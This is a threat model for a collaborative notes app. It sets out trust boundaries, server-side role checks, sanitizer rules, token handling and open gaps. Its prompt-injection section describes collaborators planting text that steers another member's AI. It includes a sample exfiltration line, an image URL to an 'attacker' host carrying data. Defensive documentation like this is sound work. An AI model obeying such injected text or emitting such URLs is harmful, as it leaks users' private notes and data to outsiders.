# Collaboration threat model

Phase 4 review of the trust boundaries in [README.md §10](README.md#10-security-boundaries) and [source-plan.md §7](source-plan.md#7-electron-specifics). For each boundary: who is trusted, what is enforced and where, and what is still open.

**Review update — 1 November 2026:** the queued-open membership race (G01) and stale live role metadata (G09) are fixed. Admission rechecks membership after queue waits, client update commits lock their validated role, and role events update open hubs/replicas. See the [sync review](../audits/2026-11-01-collaboration-sync-review.md) and [behavior matrix](../features/notebook-sync.md).

**Follow-up fixes:** unreadable/conflicting markers keep ordinary storage writers guarded (G15). Confirmed lifecycle decisions live outside the cloud directory and remain authoritative over stale markers, while newer active identities stay protected (G19). The host and Next share these profile-local records. See the [follow-up review](../audits/2026-11-01-notebook-sync-follow-up.md) for all nine follow-up fixes and remaining test limits.

## Actors and assets

| Actor | Trusted with |
|---|---|
| The local user | Everything on their own machine. |
| A collaborator (another account in a shared project) | Nothing beyond their role. Their text, comments, file names, LaTeX and images are **untrusted input** on every other member's machine. |
| AI features and the agent | Nothing they can decide. They act for the local user, but shared content can steer them (prompt injection). |
| Other local processes and web pages | Nothing. They can reach `127.0.0.1` ports. |
| The server operator | The shared documents and the account database. Not the user's local notes or the device. |

What we protect: unshared local notes and files, the user's credentials (collaboration tokens, the app password, the OpenRouter key), the integrity of shared documents (no silent loss, no forged decisions), and the device itself (no code execution from content).

## 1. Roles are enforced by the server

| What | Where |
|---|---|
| Every REST route checks the account's role for the action (`requireDocumentAction`, `requireProjectAction`, with the actor, so an AI actor gets `ai-cannot-decide`). | `server/src/auth/access.ts` |
| Sync: `open` checks document access; every update is checked per sub-document (`canWriteSubdoc`) and rejected with `forbidden` otherwise; annotation records are owner-checked (`annotation-ownership`). | `server/src/sync/session.ts`, `server/src/sync/validate.ts` |
| Role changes, member removal and account revocation are pushed to open rooms, which re-check or close the account's documents (`access-revoked`). | `server/src/sync/`, `server/src/admin/routes.ts` |
| The client role is a UI hint only. The host turns a rejection into a rollback with "Copy my unsynced text"; it never trusts its own idea of the role. | `electron/collab/core/doc-hub.ts` |

**Not enforced: a second writable channel.** Roles are enforced for traffic that reaches the server. A notebook folder that several people can write through OneDrive is a second channel with its own permissions. A collaborative viewer with OneDrive write access can change files in that folder, and an editor's or owner's installation imports them as external edits under that account's authority. Private data in the folder (`.libera/` bookkeeping, `_archive/`, recovery copies and sidecars) also follows OneDrive access instead of collaborative roles. Each contributor must use their own folder; see [notebook sync](../features/notebook-sync.md#a-onedrive-folder-that-several-people-can-write-bypasses-collaborative-roles).

**Remaining:** a member who has a role can read everything in the project for as long as they have it, and keeps any copy they made. Revocation stops future sync, not what is already on their disk.

## 2. Collaborator content is untrusted

### Rendering

| What | Where |
|---|---|
| Raw HTML in Markdown is never interpreted. react-markdown turns `raw` nodes into text; the sanitizer does the same in the preview worker. | `src/components/markdown-renderer.tsx`, `src/lib/markdown-sanitize.ts` |
| An allowlist sanitizer runs on every rendered tree: the renderer (direct and worker-prepared blocks), the preview worker, slides, search previews and the PDF export page (all use `MarkdownRenderer`), and on the HTML string of resting PDF notes before it reaches `innerHTML`. It drops `script`, `style`, `iframe`, `object`, `embed`, forms, `foreignObject`, `annotation-xml` and similar, unwraps unknown elements, drops every attribute not on the list (so every `on*` handler), empties `javascript:`, `data:`, `vbscript:` and `file:` links, and drops inline styles with `url()`, `expression()`, imports, escapes or fixed positioning. | `src/lib/markdown-sanitize.ts`, `src/lib/pdf-annotation-markdown.ts` |
| Images in a shared notebook: only `https:` and the notebook's own assets load. `http:`, scheme-relative, other same-origin paths and `data:` images show as alt text, so a collaborator cannot make readers fetch a tracking URL or hit a local route with the app's cookies. Local notes keep their previous rules. | `safeImageUrl` in `markdown-sanitize.ts`; trust from `contentTrust` or the collaboration status |
| KaTeX runs with `trust: false` everywhere (`\href`, `\includegraphics`, `\htmlStyle` and similar are refused). | `markdown-renderer.tsx` (rehype-katex defaults), `pdf-annotation-markdown.ts`, `tiptap-markdown-editor.tsx` |
| Comment bodies, suggestion reasons, notification text and member names are rendered as React text, never as HTML. | `markdown-review-ui.tsx`, `collab/notifications-bell.tsx`, `collab/**` |
| ```` ```chart ```` blocks are data only (YAML/JSON settings or CSV) and render everywhere. ```` ```mermaid ```` blocks render everywhere too: Mermaid runs with `securityLevel: "strict"` (no click callbacks or HTML labels) and its SVG is sanitized again with DOMPurify before it goes into the page. Strict mode still allows `<img>` in labels, so in a shared notebook diagram images keep only `https:` sources. Embedded HTML pages (an image whose source is an `.html` file) run in an `<iframe sandbox="allow-scripts allow-forms allow-modals allow-popups">` with an opaque origin, loaded from `/api/html-embeds/<token>/<path>`. The token is an HMAC (session secret, 7-day expiry) that names one bundle folder or file, so the frame needs no cookie and reads nothing else. Every response carries a CSP with `sandbox` and `default-src 'none'`, allowing only the bundle's own address, inline code and `data:`/`blob:`, plus `https:` in the user's own notebooks; in a shared notebook the page waits for the reader's **Run** and gets no network, and the server refuses to add embeds to a shared notebook. Notes, slides, the Visual editor and PDF export use these; AI chat, search previews and citation cards do not pass `renderCodeBlock`, so a page shows as `[title]` text there. | `src/lib/html-embeds.ts`, `src/lib/storage/html-embeds.ts`, `src/app/api/html-embeds/`, `html-embed-frame.tsx`; see `docs/features/charts-and-live-html.md` |
| The WYSIWYG editor parses Markdown through the TipTap schema; only schema nodes and marks exist, and links use TipTap's protocol check. | `src/lib/tiptap-markdown.ts` |
| Tests: a table of hostile inputs, plus proof that the sanitized tree equals the unsanitized one for all Libera syntax. | `scripts/collab/p4d-sanitize.test.ts` |

**Remaining:**
- Shared-document detection uses the first path segment against the shared notebooks in the host status. Windows without the collaboration bridge (the hidden PDF export window) render with the local rules, so an export of a shared note can load its `http:` images, and its embedded HTML pages run without waiting for **Run** and with `https:` network access (true for slide decks as well as notes).
- AI chat and agent output are rendered with the local rules. Text that a prompt injection got the model to write (for example an image URL carrying data) is treated like the user's own note. See §3.
- Links are not filtered by host: a collaborator can link to any `https:` site. Clicking opens it in the system browser.
- `id` attributes from footnotes are kept as GFM writes them (`user-content-` prefix); there is no general DOM-clobbering guard because raw HTML cannot create elements.

### LaTeX builds

| What | Where |
|---|---|
| Builds run with `shell_escape=f`, `openin_any=p`, `openout_any=p` (and `-no-shell-escape` for exports), so a shared `.tex` cannot run commands or read and write outside the build directory. | `src/lib/latex/build.ts`, `src/lib/latex-export.ts` |

**Remaining:** TeX is Turing complete. A hostile document can still burn CPU for the 4-minute compile timeout or produce a huge PDF.

### File names from the manifest

| What | Where |
|---|---|
| The server rejects manifest entries whose paths are absolute, contain `.` or `..` or empty segments, forbidden or control characters, Windows reserved names, trailing dots or spaces, or the reserved `.libera` prefix (`manifestPathError`). | `src/lib/collab/protocol/schema.ts`, `server/src/sync/validate.ts` |
| The host validates again before touching disk. Entries that would clash on a case-insensitive file system (same `manifestPathKey`: NFC, lower case) get one deterministic winner and visible suffixes for the rest, so no two entries write one file. | `electron/collab/notebooks/service.ts`, `layout.ts` |
| Content is never passed to a shell or used as a path except through those checks. | (source plan §7) |

**Remaining:** clashing names are renamed on disk ("notes (2).md"), so the on-disk name can differ from the shared name; a collaborator can use that to make a file look like another one in the file tree.

## 3. AI and prompt injection through shared content

A collaborator can write text aimed at another member's AI: in a document, a comment, a file name, or an `AGENT_NOTES.md` in the shared notebook.

| What | Where |
|---|---|
| AI can never decide. The server refuses review approvals and suggestion accept/reject from an actor of kind `ai` (`ai-cannot-decide`), whatever the user's role. | `server/src/auth/access.ts`, `server/src/api/reviews.ts` |
| The agent cannot write to a shared notebook: its file tools refuse shared paths and tell the model to describe the change instead. AI features that edit shared documents go through the host with `provenance` and create suggestions, which a human accepts. | `src/lib/agent/tools.ts`, `src/lib/collab/shared-notebook.ts`, `electron/collab/control/routes-docs.ts` |
| Every AI-originated update carries provenance into the server's update log, so it is attributable and revertible. | `src/lib/collab/protocol/actor.ts`, server update log |

**Remaining:**
- Injection can still steer what the model **says** to the local user and what it **reads**: the agent can read shared notes and, within its permissions, other local files, and could be told to quote them into a suggestion that collaborators see. Suggestions are visible and must be accepted, but nothing stops the text of a pending suggestion from containing data.
- AI chat output is rendered with the local image rules (§2), so a model tricked into writing `![](http://attacker/?q=…)` would load that URL. Rendering AI output with `contentTrust="shared"` closes this; it is not done yet.
- The model provider receives whatever context the user's AI features send, including shared content.

## 4. Tokens and local surfaces

### Collaboration tokens

| What | Where |
|---|---|
| Access tokens are short-lived JWTs (15 min) kept in memory only. | `electron/collab/control/account.ts` |
| Refresh tokens rotate on every use; refreshes are single-flight so two refreshes never race. | `account.ts`, `core/sync-client.ts` |
| The refresh token is encrypted by the main process with Electron `safeStorage` (`session.bin`). On Linux with the `basic_text` backend, or without safeStorage, it stays in memory and the user signs in each launch. | `electron/collab-host.cjs` (`handleSecret`), `account.ts` |
| Diagnostics and telemetry never include tokens, emails, document text or names: telemetry is counts only; diagnostics are built from ids and counts and then scrubbed (forbidden keys removed, tokens, emails and paths redacted in strings). | `core/telemetry.ts`, `control/routes-diagnostics.ts`, tests in `p4d-telemetry.test.ts` and `p4d-diagnostics.test.ts` |

**Remaining:** anything running as the user can ask `safeStorage` (the OS keychain) for the same secret while Libera's process identity is unlocked; this is the usual desktop limit.

### Automatic sign-in on the person's other computers

The data folder is usually synced between one person's computers. A signed-in computer writes `<library>/.libera/collab-sign-in.json` so the others sign in without the collaboration password. Sign-out is the exception: see "Sign out by hand" below.

| What | Where |
|---|---|
| **What the file holds.** A *device grant*, not a refresh token. Refresh tokens rotate, and reuse revokes the whole family, so a shared copy would sign both computers out. A grant never rotates, and each exchange (`POST /v1/auth/device-grants/sign-in`) starts a new refresh family. The server stores only grant hashes, keeps at most 10 active per account, gives them the refresh-token lifetime, and rate-limits the exchange per IP. | `server/src/api/auth.ts`, migration `005_device_grants.sql` |
| **Encryption.** AES-256-GCM, with a key derived by scrypt (N=2^17, r=8, p=1) from the exact **Libera master password**, matching local authentication without Unicode normalization. The header (format and KDF parameters) is authenticated data. Synced files are limited to 16 KiB before parsing; total scrypt memory is capped at 128 MiB and work at the default derivation's cost. Account, email, server and grant are all inside the ciphertext. | `electron/collab/control/shared-sign-in.ts` |
| **How the host gets the password.** The master password reaches the host only from Next's login route after it has verified the password, and from main when the password changes. `/api/collab/account/unlock` is not proxied to windows. The password and key live in the host's memory for the launch only. | `src/app/api/auth/login/route.ts`, `src/lib/collab/host-client.ts`, `electron/collab-host.cjs` |
| **Sign out by hand.** Signing out on a computer turns automatic sign-in off there. It stays off until the person signs in by hand again, or chooses **Continue as …** in the sign-in form. The button submits the displayed account ID and server; the host rejects a changed identity before exchanging the grant. It may replace a remembered account because the person explicitly selected it. The preference in `userData/collab/auto-sign-in.json` is saved before installing the session; a write failure leaves the computer signed out, and a failed installation restores opt-out. The file is not synced. | `shared-sign-in.ts` (`beforeSignOut`, `offer`, `continueFromOtherComputer`), `collab-account-dialog.tsx` |
| **The offer never carries the grant.** `GET /account/shared-sign-in` returns only the email, server and account id. When Libera opened on a still-valid login cookie, the host has no master password, so the offer is `locked`. The form then asks for the master password: `/api/auth/collab-unlock` checks it in Next, then unlocks the host. | `routes-account.ts`, `src/app/api/auth/collab-unlock/route.ts` |
| **A sign-in by hand survives restarts.** Version 2 of `userData/collab/share-intent.json` binds the account and server to a hash of the shared file seen at sign-in (or its absence). Restarting before unlock can still replace that same file, but a newer synced choice, including a later tombstone, cancels the pending replacement. Old version 1 intents lack that snapshot and cannot authorize replacement; sign in again to renew the choice. | `shared-sign-in.ts` (`signedInByHand`, `replaceWanted`) |
| **Recovering from delays and failures.** While the sign-in dialog is open it checks for a shared offer every 15 seconds and on focus/reconnection, with a **Check again** action. Transient exchange errors retain the choice and its explanation; stale or revoked offers refresh without hiding the error or silently selecting a different account. Timers and listeners stop when the dialog closes. | `collab-account-dialog.tsx` (`ContinueFromOtherComputer`) |
| **Stop on all computers.** "Also stop automatic sign-in on my other computers" first revokes every grant on the server, then leaves a tombstone. Signed-in computers do not mint a new grant over the tombstone. Background grant creation also checks server state: a stale revoked grant cannot renew, and a device missing the file cannot restart sharing when the account's grants have all expired or been revoked. A sign-in by hand can offer a new grant. If the server cannot be reached, the sign-out fails before writing local state. | `routes-account.ts`, `shared-sign-in.ts`, `server/src/api/auth.ts` |
| **Collab password change and recovery.** Changing the collaboration password, administrator password resets, and disabling an account revoke every grant along with the affected sessions. Account locks and transactions serialize grant exchange with revocation, so an exchange cannot create a surviving session after a password reset. Enabling a disabled account does not revive old grants. | `server/src/api/auth.ts`, `server/src/admin/accounts.ts` |
| **Who may replace the file.** A computer that cannot read the file (another master password, another account, a tombstone, or a damaged or half-synced file) leaves it alone, unless the person signed in by hand there. A file that exists but cannot be read right now, such as an online-only placeholder while offline, is never treated as missing. | `shared-sign-in.ts` (`share`) |
| **Account switching.** A computer that remembers a different account never switches to the file's account silently. | `shared-sign-in.ts` (`adopt`) |
| **Background recovery.** Polls retry transient failures and renew grants as expiry approaches even when the file is unchanged. Replacements compare the file again before committing, preserving a newer synced choice. Failed writes keep pending work for retry. Shutdown and explicit account actions invalidate pending automatic sign-ins, including those queued behind runtime work. | `shared-sign-in.ts`, `runtime.ts` |
| **Master password changes.** Main supplies the verified previous password as well as the new one, so a host that has not received an unlock can rewrap the file. A transient write failure retains the rewrap in memory for retry. This changes the encryption of the current file; it does not revoke the underlying grant. | `electron/main.cjs`, `electron/collab-host.cjs`, `shared-sign-in.ts` |

**Remaining:**
- **Offline guessing.** Anyone who gets the file can try to guess the master password offline. Scrypt slows this down, but a weak master password is still weak. Grants are revocable ("stop on all computers", or a collab password change).
- **Old copies.** Sync services keep earlier versions of the file. That is why "stop on all computers" revokes on the server rather than only deleting the file.
- **Master password changes and backups.** Rewrapping the current file cannot change its earlier synced versions. Someone who knows the old master password can still use a grant from an old copy until it expires or is revoked. Use "stop on all computers" or change the collaboration password to revoke those copies.
- **Revocation the file doesn't show.** After a revocation that leaves the file in place, such as a collab password change, the file holds a dead grant until some computer signs in by hand. Computers that try it see one refused attempt and fall back to the normal sign-in form.
- **Folders shared with other people.** If the data folder is shared with someone else, they can only use the file if they also know this person's master password.

Review findings and validation: [credential sync review](credential-sync-review.md).

### The host control API

| What | Where |
|---|---|
| Binds to `127.0.0.1` only, with a per-launch random bearer token compared in constant time, and answers only `Host: 127.0.0.1:<port>` or `localhost:<port>` (DNS rebinding). A web page cannot add the bearer header without a CORS preflight, which the API does not grant. | `electron/collab/control/server.ts` |
| The token is given only to the Next server's environment; the renderer reaches the host through `/api/collab/*`, which requires the app session and adds the token server-side. | `electron/collab-host.cjs`, `src/app/api/collab/[...path]/route.ts` |
| Renderers get MessagePorts to documents only from trusted app frames (`isTrustedFrame`). | `collab-host.cjs` |

**Remaining:** a local process running as the same user can read the Next server's environment or memory and so the token. The control API is not a boundary against the user's own malware.

### Renderer sandbox

| What | Where |
|---|---|
| The main, setup, PDF-export and pop-out windows set `sandbox: true`, `contextIsolation: true`, `nodeIntegration: false`. Electron 20+ also defaults to the sandbox; the explicit flag guards against regressions. | `electron/main.cjs` |
| The preload uses only sandbox-safe modules (`electron`'s contextBridge, ipcRenderer, webFrame) and exposes a fixed set of `window.libera*` functions; anything that needs Node runs in main behind IPC. | `electron/preload.cjs` |
| A test loads the real preload into a sandboxed Electron window and compares every API with an unsandboxed load. | `scripts/collab/p4d-sandbox.test.ts` |
| Navigation is limited: child windows only for known same-origin pages, external URLs go to the system browser. | `main.cjs` (`setWindowOpenHandler`, `will-navigate`) |

**Remaining:**
- The preferences overlay (`electron/preferences-overlay.cjs`) does not set `sandbox` explicitly; it relies on Electron's default.
- IPC handlers in main are the real boundary now. They validate their inputs individually; there is no central schema check, and a renderer compromise could call any exposed channel.
- No Content-Security-Policy is set on the app pages, so a sanitizer gap would not be backstopped by CSP.

## 5. Operations

| What | Where |
|---|---|
| The hourly divergence check compares each fully acked replica with the server's digest at equal state vectors, recovers by re-opening with the server's full state (never discarding local data), and reports failures as a telemetry counter the server alerts on. | `electron/collab/core/divergence.ts`, `server/src/admin/digest.ts`, `server/src/admin/telemetry.ts` |
| Telemetry respects the server's rate limit (6 reports per minute per account, `retry-after`) and is off while signed out. | `core/telemetry.ts` |

**Remaining:** a divergence the full re-open cannot fix (local deletions the server never received) stays reported as "unresolved" for an operator; the host does not push delete-only state on its own.

## Live PDFs

A shared PDF's marks come from collaborators, so every field is untrusted.

| Control | Where |
|---|---|
| The server checks every mark's shape, colours, numbers and sizes, and that `createdBy` is the sender. Who made a mark never changes, and a mark is never removed, only marked deleted. Any member who can annotate may change any mark, by design. | `server/src/sync/validate.ts`, `src/lib/collab/protocol/pdf.ts` |
| Clients validate again on read, with the same code, and skip what fails. Colours must be hex: they reach SVG and CSS. | `src/lib/collab/pdf/model.ts` |
| Note text is Markdown from collaborators. It renders through the same sanitizer as other shared content. | `src/lib/pdf-annotation-markdown.ts`, `src/lib/markdown-sanitize.ts` |
| A change to a mark must name its sender as `updatedBy`, unless the sender already was. A write that lost a concurrent tie-break cannot be judged by the merged value, so a value equal to the one before the update is allowed. A member can therefore leave a mark's existing `updatedBy` in place by writing the same value. This affects the label only: the sender is still recorded with the update, and any member may change any mark. | `server/src/sync/validate.ts` |
| Presence is checked field by field, capped in size, and rate limited per socket. Names render as text. | `src/lib/collab/pdf/presence.ts`, `server/src/sync/session.ts` |
| Any member can make a PDF document by opening one, so its id must hash from the project and file, the project must be theirs and a notebook, and each project has a document limit. The file is not checked against the manifest, because a client may open a PDF whose manifest update is still queued. | `server/src/sync/server.ts` |
| Only the owner can turn on live PDFs, and it cannot be turned off, because marks would be stranded. | `server/src/sync/validate.ts` |
